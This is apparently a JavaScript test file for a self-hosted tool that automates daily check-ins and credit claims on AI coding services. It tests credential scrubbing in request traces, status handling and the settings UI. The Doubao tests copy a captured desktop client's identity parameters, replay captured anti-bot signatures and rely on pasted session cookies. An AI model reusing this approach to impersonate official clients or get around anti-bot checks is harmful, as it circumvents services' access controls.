    // 前提：这次真的换了凭据（否则测的是"旧串仍在集合里"，不是这条路径）
    assert.equal(JSON.parse(kv.store.get("v1:acct:traceable:S1")).cred.apiKey, NEW, "前提：本轮发生了凭据轮换");
    const traceKey = [...kv.store.keys()].find((k) => k.startsWith("v1:trace:"));
    assert.ok(traceKey, "前提：该写一条请求记录");
    const call = JSON.parse(kv.store.get(traceKey)).steps[0].calls[0];
    assert.ok(!(call.reqBody || "").includes(OLD), `旧串进了请求记录的请求体：${call.reqBody}`);
    assert.ok(!(call.resBody || "").includes(OLD), `旧串进了请求记录的响应体：${call.resBody}`);
    assert.ok(!kv.store.get(traceKey).includes(OLD), "旧串进了请求记录键");
    const runKey = [...kv.store.keys()].find((k) => k.startsWith("v1:run:traceable:"));
    assert.ok(!kv.store.get(runKey).includes(OLD), "旧串进了运行日志");
  } finally { stub.restore(); }
});

test("[trace] 请求体里的凭据也必须洗掉（69 云登录把密码放进 POST body）", async () => {
  // 上一条只测了请求头与响应体：它的 reqBody 是 {code:"C1"}，不含凭据。
  // 69 云是唯一把密码写进请求体的工具（/auth/login 的 {email, passwd}），
  // 如果 writeTrace 漏洗 reqBody，密码会明文落进 v1:trace: 键。
  // 这条专门构造一个"请求体含 secret"的场景，守那一行脱敏。
  const kv = fakeKv();
  const env = envFor(kv);
  const tool = TRACE_TOOL([{
    id: "login", label: "登录", cost: 2,
    async run(ctx) {
      await ctx.fetch("https://stub.test/auth/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email: "a@b.com", passwd: "SECRETVALUE", remember_me: "on" }),
      });
      return { status: "claimed", message: "登录成功", credits: 0 };
    },
  }]);
  kv.store.set("v1:tool:traceable", JSON.stringify({}));
  kv.store.set("v1:acct:traceable:S1", JSON.stringify({
    label: "t", cred: { seatId: "S1", apiKey: "SECRETVALUE" }, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:traceable", JSON.stringify({ day: null, entries: {} }));
  const stub = stubUpstream({ "POST /auth/login": { payload: { ret: 1 } } });
  try {
    await tickWith(kv, [tool]);
    const traceKey = [...kv.store.keys()].find((k) => k.startsWith("v1:trace:"));
    assert.ok(traceKey, "该有一条 trace 记录");
    const payload = JSON.parse(kv.store.get(traceKey));
    const reqBody = payload.steps[0].calls[0].reqBody;
    assert.ok(reqBody, "请求体要记下来");
    assert.ok(!reqBody.includes("SECRETVALUE"), "请求体里的密码必须被洗掉，不能明文落 trace");
    assert.ok(reqBody.includes("a@b.com"), "非敏感的邮箱要保留（不能整段洗没）");
    assert.ok(reqBody.includes("remember_me"), "非敏感字段要保留");
    assert.ok(!kv.store.get(traceKey).includes("SECRETVALUE"), "整个 trace 键都不能含凭据原文");
  } finally { stub.restore(); }
});

test("[trace] 请求记录页渲染格式化文本，凭据不出现在页面上", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const runKey = "v1:run:traceable:0000000000123:S1";
  kv.store.set(runKey, JSON.stringify({
    kind: "run", at: 1, tool: "traceable", uid: "S1", status: "claimed",
    steps: [{ id: "claim", status: "claimed", calls: 2 }],
  }));
  kv.store.set("v1:trace:traceable:0000000000123:S1", JSON.stringify({
    kind: "trace", at: 1, tool: "traceable", toolName: "traceable", uid: "S1", trigger: "manual", dropped: 0,
    steps: [{ id: "claim", status: "claimed", reused: false, calls: [
      { n: 1, method: "POST", url: "https://stub.test/api/claim", reqHeaders: { Authorization: "Bearer ***", "Content-Type": "application/json" }, reqBody: '{"code":"C1"}', status: 200, ms: 7, resBody: '{"ok":true,"credit":12,"echo":"***"}' },
      { n: 2, method: "POST", url: "https://stub.test/api/claim", reqHeaders: {}, reqBody: '{"code":"C2"}', status: 200, ms: 3, resBody: '{"ok":true,"credit":8}', reqTruncated: { kept: 32, total: 99 } },
    ] }],
  }));
  const page = await hit(`/runs/${encodeURIComponent(runKey)}/trace?pwd=${PASSWORD}`, { env });
  assert.equal(page.status, 200);
  assert.match(page.text, /\/api\/claim/, "页面上要能看到请求的 URL");
  assert.match(page.text, /&quot;credit&quot;: 12/, "JSON 要格式化展示（带缩进空格）");
  assert.match(page.text, /已截断：只保留 32 字符（原文 99 字符）/, "截断要如实标注");
  assert.match(page.text, /<a id="trace-claim">/, "锚点要在，详情页的链接才能落到对应步骤");
  assert.ok(!page.text.includes("SECRETVALUE"), "凭据值不能出现在页面上");
});

test("[trace] 一次请求都没有的运行也写记录：能区分「真没打上游」与「记录不存在」", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const tool = TRACE_TOOL([{ id: "noop", label: "不联网", cost: 1, async run() { return { status: "ok", message: "无事", credits: 0 }; } }]);
  kv.store.set("v1:tool:traceable", JSON.stringify({}));
  kv.store.set("v1:acct:traceable:S1", JSON.stringify({ label: "t", cred: { seatId: "S1" }, updatedAt: 1 }));
  kv.store.set("v1:schedidx:traceable", JSON.stringify({ day: null, entries: {} }));
  try {
    await tickWith(kv, [tool]);
    const traceKeys = [...kv.store.keys()].filter((k) => k.startsWith("v1:trace:"));
    assert.equal(traceKeys.length, 1, "0 请求的运行也该有记录");
    const payload = JSON.parse(kv.store.get(traceKeys[0]));
    assert.equal(payload.steps[0].calls.length, 0);
    // 路由只认 run 键：从日志键换前缀推出请求记录键，所以这里传的是 **run 键**
    const runKey = traceKeys[0].replace("v1:trace:", "v1:run:");
    const page = await hit(`/runs/${encodeURIComponent(runKey)}/trace?pwd=${PASSWORD}`, { env });
    assert.match(page.text, /无请求/, "页面上要能看出这一步没打上游");
  } finally { }
});

test("[trace] 清空日志把请求记录一起删，回执把两笔都说出来", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  kv.store.set("v1:run:qoder:0000000000123:qdr-clear", "{}");
  kv.store.set("v1:trace:qoder:0000000000123:qdr-clear", "{}");
  const done = await hit("/runs/qoder/clear", { method: "POST", env, body: form({ pwd: PASSWORD }) });
  const q = new URL(done.headers.get("location"), "https://x").searchParams;
  assert.equal(q.get("cleared"), "1");
  assert.equal(q.get("traces"), "1");
  assert.equal([...kv.store.keys()].filter((k) => k.startsWith("v1:trace:")).length, 0, "请求记录成了孤儿键");
  const back = await hit(`/runs?tool=qoder&cleared=1&traces=1&more=0&pwd=${PASSWORD}`, { env });
  assert.match(back.text, /已删除 1 条运行日志、1 份请求记录/, "回执要把两笔都说出来");
});

test("[trace] 没有记录的运行给一句实话，不伪造空记录", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const runKey = "v1:run:qoder:0000000000123:qdr-old";
  kv.store.set(runKey, JSON.stringify({ kind: "run", at: 1, tool: "qoder", uid: "qdr-old", status: "claimed", steps: [] }));
  const page = await hit(`/runs/${encodeURIComponent(runKey)}/trace?pwd=${PASSWORD}`, { env });
  assert.match(page.text, /这次运行没有请求记录/, "没有记录就该说没有");
});

// ── 豆包工作 ────────────────────────────────────────────────────────
// 2026-11-13 客户端抓包之后：detail 用 aid=1044603 能读出 daily_signin，
// 流程是 detail 只读预检 → report → checkin。detail 只负责"已签就省一次写请求"，
// code:2/失败绝不判 inactive；成功判据仍只有 checkin 的 data.checked_in。

function seedDoubao(kv, uid = "1234567890", { cookie, config } = {}) {
  kv.store.set("v1:tool:doubao", JSON.stringify(config || { profile: "client", campaignGroup: "pc_incentive_task_mvp_v3" }));
  kv.store.set(`v1:acct:doubao:${uid}`, JSON.stringify({
    label: "豆包主号",
    cred: { cookie: cookie || `i18next=zh; multi_sids=${uid}%3Aabcdef012345; sessionid=abcdef012345` },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:doubao", JSON.stringify({ day: null, entries: {} }));
  return uid;
}

const doubaoSign = (data = {}) => ({
  code: 0, msg: "",
  data: {
    checked_in: true, checkin_date: "2026-11-13", continuous_days: 3, idempotent: false,
    reward_amount: 200, reward_code: "quota_grant", reward_status: 3, reward_type: "quota_grant",
    ...data,
  },
});

const doubaoReport = () => ({ payload: { code: 0, data: null, msg: "", message: "" } });

// detail 的返回按 2026-11-13 真包裁到测试需要的字段：
// progress.total_amount + tasks[daily_signin].daily_checkin
const doubaoDetail = ({ checkedInToday = false, continuousDays = 5, totalAmount = 3900 } = {}) => ({
  payload: {
    code: 0, msg: "",
    data: {
      campaign_code: "pc_incentive_task_mvp_v3",
      progress: { total_amount: totalAmount },
      tasks: [{
        campaign_code: "daily_signin",
        task_status: checkedInToday ? 3 : 1,
        title: "每日签到",
        daily_checkin: {
          checked_in_today: checkedInToday,
          continuous_days: continuousDays,
          last_checkin_date: "2026-11-13",
          reward: { reward_amount: 200, reward_type: "quota_grant" },
          reward_status: 3,
          total_days: 17,
        },
      }],
    },
  },
});

const doubaoTick = (kv, now = cst(10)) => tickWith(kv, [findTool("doubao")], 45, now);
const doubaoView = (summary) => planOf(summary, "doubao").accounts[0];

test("[doubao] detail 预检已签：只发 1 次 detail，不碰 report/checkin", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail({ checkedInToday: true }),
  });
  try {
    const { summary, budget } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0);
    assert.match(view.message, /detail 确认/);
    assert.match(view.message, /连续 5 天/);
    assert.match(view.message, /累计 3900 额度/);
    assert.equal(stub.seen.length, 1, "已签就省掉 report + checkin，只读一次");
    assert.equal(stub.seen[0].path, "/alice/ug/campaign/v3/detail/");
    assert.equal(budget.used, 1);
  } finally { stub.restore(); }
});

test("[doubao] 请求形状：detail 带客户端身份与签名，checkin 不带签名", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign() },
  });
  try {
    const { summary, budget } = await doubaoTick(kv);
    assert.equal(doubaoView(summary).status, "claimed");
    assert.equal(stub.seen.length, 3, "detail + report + checkin");
    const [detail, report, claim] = stub.seen;

    assert.equal(detail.path, "/alice/ug/campaign/v3/detail/");
    assert.deepEqual(JSON.parse(detail.body), { campaign_group_code: "pc_incentive_task_mvp_v3" });
    const dq = new URLSearchParams(detail.query);
    assert.equal(dq.get("aid"), "1044603", "detail 必须走客户端身份，否则 code:2");
    assert.equal(dq.get("doubao_device_platform"), "desktop");
    assert.equal(dq.get("pc_version"), "2.36.11");
    assert.equal(dq.get("device_id"), "1202216710179008");
    assert.equal(dq.get("web_id"), "7699062794213803529");
    assert.equal(dq.get("tea_uuid"), "1202216710179008", "tea_uuid 取 device_id，不取 web_id");
    assert.ok(dq.get("msToken"), "detail 默认携带抓包 msToken");
    assert.ok(dq.get("a_bogus"), "detail 默认携带抓包 a_bogus");

    assert.equal(report.path, "/alice/ug/campaign/landing/report");
    assert.equal(JSON.parse(report.body).biz_event_name, "check_in");
    assert.equal(claim.path, "/alice/ug/campaign/landing/checkin");
    assert.equal(JSON.parse(claim.body).scene, "pc_incentive_task_mvp_v3");
    const cq = new URLSearchParams(claim.query);
    assert.equal(cq.get("aid"), "1044603");
    assert.equal(cq.get("device_id"), "1202216710179008");
    assert.equal(cq.get("web_id"), "7699062794213803529");
    assert.ok(!cq.get("msToken") && !cq.get("a_bogus"), "签到不带过期签名，少一个失败变量");
    assert.ok(!claim.query.includes("sessionid"), "Cookie 不许出现在 query 里");
    assert.equal(claim.headers.Cookie, "i18next=zh; multi_sids=1234567890%3Aabcdef012345; sessionid=abcdef012345");
    assert.equal(claim.headers["Agw-Js-Conv"], "str");
    assert.equal(budget.used, 3);
  } finally { stub.restore(); }
});

test("[doubao] detail code:2 不判 inactive：继续 checkin，签到成功", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": { payload: { code: 2, message: "campaign not found" } },
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign() },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "claimed", "detail 读不到活动组，不代表签到不行");
    assert.equal(view.credits, 200);
    // 签名版 detail 失败后还会无签名重试一次，但绝不因此拦住 checkin
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/v3/detail/")).length, 2);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/checkin")).length, 1);
  } finally { stub.restore(); }
});

test("[doubao] detail 登录失效：直接 login_required，不发签到", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": { payload: { code: 710012001, message: "登录已过期" } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "login_required");
    assert.match(view.message, /重新抓取完整 Cookie/);
    assert.equal(stub.seen.length, 1, "登录失效时不该再打 checkin");
  } finally { stub.restore(); }
});

test("[doubao] detail 签名过期：去掉签名重试一次后成功", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": (rec) => (
      rec.query.includes("a_bogus") || rec.query.includes("msToken")
        ? { status: 500, payload: { code: 0 } }
        : doubaoDetail()
    ),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign() },
  });
  try {
    const { summary } = await doubaoTick(kv);
    assert.equal(doubaoView(summary).status, "claimed");
    const details = stub.seen.filter((r) => r.path.endsWith("/v3/detail/"));
    assert.equal(details.length, 2, "先带签名、再退到无签名");
    assert.ok(details[0].query.includes("a_bogus"));
    assert.ok(!details[1].query.includes("a_bogus"));
  } finally { stub.restore(); }
});

test("[doubao] report 失败不影响签到（best-effort）", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": { status: 500, payload: {} },
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign() },
  });
  try {
    const { summary } = await doubaoTick(kv);
    assert.equal(doubaoView(summary).status, "claimed", "落地页事件失败只该被忽略，不该拖红整轮");
  } finally { stub.restore(); }
});

test("[doubao] 周一翻倍：reward_amount=400 要原样记进 credits", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign({ reward_amount: 400, checkin_date: "2026-11-02" }) },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "claimed");
    assert.equal(view.credits, 400, "周一翻倍不该被任何 || 兜底吃掉");
  } finally { stub.restore(); }
});

test("[doubao] idempotent=true：算 already，不重复记额度", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign({ idempotent: true }) },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0);
    assert.match(view.message, /幂等重放/);
  } finally { stub.restore(); }
});

test("[doubao] 710012001：报 login_required，不重试", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: { code: 710012001, message: "登录已过期，请重新登录" } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "login_required");
    assert.match(view.message, /重新抓取完整 Cookie/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/checkin")).length, 1, "不重试");
  } finally { stub.restore(); }
});

test("[doubao] 710010702：报 pending（今天没开门），不是 error", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: { code: 710010702, message: "活动尚未开始" } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "pending", "未开放是正常等待，染红等于训练用户忽略红条");
    assert.match(view.message, /尚未开放|还没开放/);
  } finally { stub.restore(); }
});

test("[doubao] checkin code:2 campaign not found：报 inactive", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: { code: 2, message: "campaign not found" } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "inactive");
    assert.match(view.message, /campaign not found/);
    assert.ok(!stub.seen.some((r) => r.path === "/alice/user/launch"), "launch 永远不该出现");
  } finally { stub.restore(); }
});

test("[doubao] checkin 5xx / 超时：报 waiting（可能已生效），绝不报 error", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { status: 502, payload: { code: 0 } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "waiting");
    assert.match(view.message, /可能已经在服务端生效/);
  } finally { stub.restore(); }
});

test("[doubao] checkin 未确认 + detail 复核已签：算 already，额度记 0", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  let detailCalls = 0;
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": () => {
      detailCalls += 1;
      // 第一次预检未签，第二次复核已签
      return doubaoDetail({ checkedInToday: detailCalls > 1 });
    },
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: { code: 0, data: { checked_in: false } } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0, "没有被 checkin 确认的成功不许记额度");
    assert.match(view.message, /detail 显示今日已签/);
    assert.equal(detailCalls >= 2, true);
  } finally { stub.restore(); }
});

test("[doubao] checkin 未确认 + detail 也读不到：报 waiting，不假装成功", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: { code: 0, data: { checked_in: false } } },
  });
  try {
    const { summary } = await doubaoTick(kv);
    const view = doubaoView(summary);
    assert.equal(view.status, "waiting");
    assert.equal(view.credits, 0, "没有被确认的成功不许记额度");
  } finally { stub.restore(); }
});

test("[doubao] 账号标识：multi_sids 优先，退 LARK_SUITE_ACCESS_TOKEN，不拿 uid_tt 兜底", () => {
  assert.equal(uidFromCookie({ cookie: "a=1; multi_sids=1234567890%3Axyz" }), "1234567890");
  assert.equal(uidFromCookie({ cookie: "multi_sids=1234567890:xyz" }), "1234567890", "未编码的冒号也要认");
  const token = mkJwt({ doubao_uid: "99887766", exp: cst(60) });
  assert.equal(uidFromCookie({ cookie: `LARK_SUITE_ACCESS_TOKEN=${token}` }), "99887766");
  assert.equal(uidFromCookie({ cookie: "a=1", uid: "manual" }), "manual", "两个关键字段都没有时才退到手填");
  // uid_tt 是 tt_ 前缀的站点侧标识，不是豆包账号 id：拿它当键名会把同一个号分裂成两条记录
  assert.equal(uidFromCookie({ cookie: "uid_tt=10ed874e422c0dc90e3f0364a2488b17" }), "");
});

test("[doubao] Cookie 粘贴形态：多行、带 cookie: 前缀都能拼回一条", () => {
  assert.equal(normalizeCookie("cookie: a=1;\ncookie: b=2\n"), "a=1; b=2");
  assert.equal(normalizeCookie("a=1; b=2"), "a=1; b=2");
  assert.equal(normalizeCookie("  Cookie:  a=1  \r\n\r\n b=2 "), "a=1; b=2");
});

test("[doubao] 「测试」走 detail 只读校验：登录态 + 今日状态", async () => {
  const exp = cst(60);
  const token = mkJwt({ doubao_uid: "99887766", exp });
  const tool = findTool("doubao");
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail({ checkedInToday: true, continuousDays: 5 }),
  });
  try {
    const healthy = await tool.validate({
      account: { cred: { cookie: `LARK_SUITE_ACCESS_TOKEN=${token}; sessionid=x` } },
      config: {}, now: cst(0), fetch: (u, i) => fetch(u, i),
    });
    assert.equal(healthy.status, "ok");
    assert.match(healthy.message, /登录态有效/);
    assert.match(healthy.message, /账号 99887766/);
    assert.match(healthy.message, /今日已签/);
    assert.match(healthy.message, /连续 5 天/);
    assert.match(healthy.message, /还剩 2 天|还剩 3 天/, "60 小时该报 2–3 天");
  } finally { stub.restore(); }

  const expired = await tool.validate({
    account: { cred: { cookie: `LARK_SUITE_ACCESS_TOKEN=${token}` } }, config: {}, now: exp + 1,
  });
  assert.equal(expired.status, "login_required");

  const unreadable = await tool.validate({ account: { cred: { cookie: "a=1" } }, config: {}, now: cst(0) });
  assert.equal(unreadable.status, "error");
  assert.match(unreadable.message, /解不出账号标识/);
});

test("[doubao] 「测试」detail 失效：按原因报 login/inactive，不伪装成功", async () => {
  const tool = findTool("doubao");
  const cookie = "multi_sids=99887766%3Axyz; sessionid=x";
  const loginStub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": { payload: { code: 710012001, message: "登录已过期" } },
  });
  try {
    const out = await tool.validate({ account: { cred: { cookie } }, config: {}, now: cst(0), fetch: (u, i) => fetch(u, i) });
    assert.equal(out.status, "login_required");
    assert.match(out.message, /重新抓取整段 Cookie/);
  } finally { loginStub.restore(); }

  const inactiveStub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": { payload: { code: 2, message: "campaign not found" } },
  });
  try {
    const out = await tool.validate({ account: { cred: { cookie } }, config: {}, now: cst(0), fetch: (u, i) => fetch(u, i) });
    assert.equal(out.status, "error");
    assert.match(out.message, /code:2/);
    assert.match(out.message, /不代表签到一定失败/);
  } finally { inactiveStub.restore(); }
});

test("[doubao] 到期时间从 LARK_SUITE_ACCESS_TOKEN 的 exp 解出，解不出就不猜", () => {
  const exp = cst(60);
  const token = mkJwt({ doubao_uid: "99887766", exp });
  const found = findTool("doubao").uidOf({ cookie: `LARK_SUITE_ACCESS_TOKEN=${token}` });
  assert.deepEqual(found, { uid: "99887766", cred: { expiresAt: String(exp) } });
  assert.equal(findTool("doubao").uidOf({ cookie: "a=1", uid: "manual" }), "manual");
});

test("[doubao] 没保存过工具配置也能跑：默认客户端身份 + 抓包设备参数", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  kv.store.delete("v1:tool:doubao");
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail(),
    "POST /alice/ug/campaign/landing/report": doubaoReport(),
    "POST /alice/ug/campaign/landing/checkin": { payload: doubaoSign() },
  });
  try {
    const { summary } = await doubaoTick(kv);
    assert.equal(doubaoView(summary).status, "claimed", "空配置要按 client + 默认活动组跑");
    const detail = stub.seen.find((r) => r.path.endsWith("/v3/detail/"));
    const q = new URLSearchParams(detail.query);
    assert.equal(q.get("aid"), "1044603", "没保存配置时也要落到默认的客户端身份");
    assert.equal(q.get("device_id"), "1202216710179008");
    assert.equal(q.get("web_id"), "7699062794213803529");
    const claim = stub.seen.find((r) => r.path.endsWith("/checkin"));
    assert.equal(JSON.parse(claim.body).scene, "pc_incentive_task_mvp_v3");
  } finally { stub.restore(); }
});

test("[doubao] 旧配置 profile=work：打开配置页自动迁到 client 并保存", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:doubao", JSON.stringify({
    profile: "work", campaignGroup: "pc_incentive_task_mvp_v3",
    deviceId: "1202216710179008", webId: "7699062794213803529",
  }));
  const env = envFor(kv);
  const page = await authed("/tool/doubao/settings", env);
  assert.equal(page.status, 200);
  assert.match(page.text, /已自动切换为「客户端」/);
  assert.ok(page.text.includes('value="client" selected'), "下拉框应选中客户端，而不是旧的工作端");
  const saved = JSON.parse(kv.store.get("v1:tool:doubao"));
  assert.equal(saved.profile, "client");
  assert.equal(saved.profileMigrated, "1");
  assert.equal(saved.deviceId, "1202216710179008", "迁移只动 profile，不该丢其它配置");
});

test("[doubao] 已经迁移过、又主动选回 work：不再强制改回 client", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:doubao", JSON.stringify({ profile: "work", profileMigrated: "1" }));
  const env = envFor(kv);
  const page = await authed("/tool/doubao/settings", env);
  assert.equal(page.status, 200);
  assert.ok(page.text.includes('value="work" selected'), "用户主动保存的 work 应保持选中");
  assert.equal(JSON.parse(kv.store.get("v1:tool:doubao")).profile, "work");
});

test("[doubao] cron 侧：空配置不再把整个工具跳过", async () => {
  const kv = fakeKv();
  seedDoubao(kv);
  kv.store.delete("v1:tool:doubao");
  const stub = stubUpstream({
    "POST /alice/ug/campaign/v3/detail/": doubaoDetail({ checkedInToday: true }),
  });
  try {
    const { summary } = await tickWith(kv, [findTool("doubao")], 45, cst(10));
    assert.equal(planOf(summary, "doubao").skipped, undefined, "空配置不该进 skipped");
    assert.equal(doubaoView(summary).status, "already");
  } finally { stub.restore(); }
});

test("[qoder] 新增账号页顶部有醒目的订阅门槛提示（只此一家），且排在教程与表单之前", async () => {
  const env = envFor(fakeKv());
  const page = await authed("/account/new?tool=qoder", env);
  assert.equal(page.status, 200);
  assert.match(page.text, /class="notice warn"/, "缺少醒目的提示框");
  assert.match(page.text, /Qoder 现在要订阅账号才能签到领取积分/, "提示标题丢了订阅门槛");
  assert.match(page.text, /免费账号填好凭据也领不到积分/, "提示正文要说清后果");
  const noticeAt = page.text.indexOf('class="notice warn"');
  const tutboxAt = page.text.indexOf('class="tutbox"');
  assert.ok(noticeAt >= 0 && tutboxAt >= 0 && noticeAt < tutboxAt, "提示要放在教程与表单之前，别被长教程挤到看不见");
  // 界面不认具体工具：别家的新增账号页不该冒出这条提示
  for (const id of ["minimax", "trae", "workbuddy"]) {
    const other = await authed(`/account/new?tool=${id}`, env);
    assert.equal(other.status, 200);
    assert.ok(!other.text.includes('class="notice'), `${id} 的新增账号页不该有这条提示`);
    assert.ok(!other.text.includes("需要订阅") && !other.text.includes("要订阅账号"), `${id} 的新增账号页串进了订阅提示`);
  }
});

test("[doubao] 界面隐藏但代码/注册表保留：导航、首页、说明、日志筛选都不见它", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const tool = findTool("doubao");
  assert.ok(tool, "豆包工作不能从注册表删掉 —— 只是界面暂时隐藏");
  assert.equal(tool.hidden, true, "豆包工作该带 hidden 标记");
  assert.equal(visibleTools().some((t) => t.id === "doubao"), false, "可见工具清单里不该有豆包工作");
  assert.equal(visibleTools().some((t) => t.id === "minimax"), true, "MiniMax 该照常可见");

  // 首页：没有豆包卡片，也没有指向它的链接；别家照常
  const home = await authed("/", env);
  assert.equal(home.status, 200);
  assert.ok(!home.text.includes("豆包工作"), "首页卡片/导航不该出现豆包工作");
  assert.ok(!home.text.includes("/tool/doubao"), "首页不该有豆包工作的链接");
  assert.ok(home.text.includes("/tool/minimax"), "MiniMax 卡片该在首页");
  assert.ok(home.text.includes("/tool/qoder"), "Qoder 卡片该在首页");

  // 说明页的「已注册的工具」清单也不列它
  const help = await authed("/help", env);
  assert.ok(!help.text.includes("豆包工作"), "说明页工具清单不该出现豆包工作");
  assert.ok(help.text.includes("MiniMax Code"), "说明页该列出 MiniMax Code");
  assert.ok(!help.text.includes("doubao"), "说明页不该露出豆包工作的 id");

  // 运行日志：筛选栏没有豆包按钮；「全部」列表也不显示豆包旧日志（别家照常）
  kv.store.set("v1:run:doubao:0000000000123:u1", "{}");
  kv.store.set("v1:run:qoder:0000000000124:u1", "{}");
  const runs = await authed("/runs", env);
  assert.ok(runs.text.includes("qoder/u1"), "别家日志该照常显示");
  assert.ok(!runs.text.includes("doubao/u1"), "豆包旧日志不该出现在「全部」列表");
  assert.ok(!runs.text.includes("/runs?tool=doubao"), "筛选栏不该有豆包按钮");

  // 直接 URL 仍在：隐藏 ≠ 删除或停用，旧书签 / 配置页照常能开
  assert.equal((await authed("/tool/doubao", env)).status, 200, "直接打开工具页该仍然可用");
  assert.equal((await authed("/tool/doubao/settings", env)).status, 200, "配置页该仍然可用");

  // /api/state 是给外部看板的注册表事实，仍列出全量（只加 hidden 标记，不删条目）
  const state = JSON.parse((await authed("/api/state", env)).text);
  const entry = state.tools.find((t) => t.id === "doubao");
  assert.ok(entry, "/api/state 仍应列出注册表中的豆包工作");
  assert.equal(entry.hidden, true, "/api/state 该标出它只是界面隐藏");
});

// ═══════════ MiniMax Code ═══════════
//
// 凭据是 OAuth Bearer token（mmoat_/mmort_），不是 JWT、没有设备头与验证码。
// 方言要点：业务码在 base_resp.status_code（HTTP 200 也可能是错）；timezone_id 必填走 query；
// 今日已领 = is_today && status===3；points 已含 bonus_points 不得相加；
// claim_result 1=领到、2=已领过；expiresAt 只能由续期响应的 expires_in 自算。

const MM_HOST = "agent.minimax.cn";
const MM_ACCOUNT_HOST = "account.minimax.cn";
const MM_STATUS = "GET /minimax-cloud/api/v1/signin/status";
const MM_CLAIM = "POST /minimax-cloud/api/v1/signin/claim";
const MM_BALANCE = "GET /minimax-cloud/api/v1/credit/details";
